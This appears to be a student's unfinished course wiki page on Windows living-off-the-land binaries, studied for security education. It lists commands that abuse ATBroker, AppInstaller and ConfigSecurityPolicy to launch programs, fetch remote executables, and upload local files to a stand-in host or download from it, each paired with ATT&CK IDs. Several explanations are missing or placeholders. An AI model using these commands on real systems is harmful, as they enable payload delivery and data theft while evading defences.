## [Main DOC😱](https://github.com/sophialevasseur/SEC-335/wiki/Week-3-%E2%80%90-Living-off-the-Land)

### 1: 🌻`Atbroker.exe`🌻
* The exact command you ran:
   *  `ATBroker.exe /start malware`
* a screenshot of YOUR output:

<img width="341" height="117" alt="image" src="https://github.com/user-attachments/assets/9df75005-c39e-46fb-b4d2-8f2e15684495" />

***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * EXPLAIN
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/Atbroker/)

### 2: 🌻`change.exe`🌻
* The exact command you ran:
   *  `change.exe champuser`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * If an attacker uses change.exe they can gain the ability to perform System Binary Proxy Execution.
* The MITRE ATT&CK technique ID:
    * System Binary Proxy Execution: **T1218**
* [source](https://lolbas-project.github.io/lolbas/Binaries/Change/)

### 3: 🌻`AppInstaller.exe`🌻
* The exact command you ran:
   *  `start ms-appinstaller://?source=https://www.example.org/file.exe`
* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Allows attackers to bypass built-in browser warnings and security filters like Microsoft Defender SmartScreen when tricking users into installing malicious software.
* The MITRE ATT&CK technique ID:
    * Ingress Tool Transfer: **T1105**
* [Source](https://lolbas-project.github.io/lolbas/Binaries/AppInstaller/)

### 4: 🌻`ConfigSecurityPolicy.exe`🌻
* The exact command you ran:
 * Upload:
   *  `ConfigSecurityPolicy.exe C:\Windows\Temp\file.ext https://www.example.org/file.ext`
 * Download
   *  `ConfigSecurityPolicy.exe https://www.example.org/file.ext`

* a screenshot of YOUR output:


***

* An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * Attackers can use `ConfigSecurityPolicy` to download malicious payloads or upload data without triggering security alarms.
* The MITRE ATT&CK technique ID:
    * Exfiltration Over Web Service: **T1567**
* 

### 5: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **

### 6: 🌻``🌻
1. The exact command you ran:
   *  ``
2. a screenshot of YOUR output:


***

3. An explanation paragraph describing what the output reveals to an attacker (reference specific fields from your output):
   * 
4. The MITRE ATT&CK technique ID:
    * : ** **
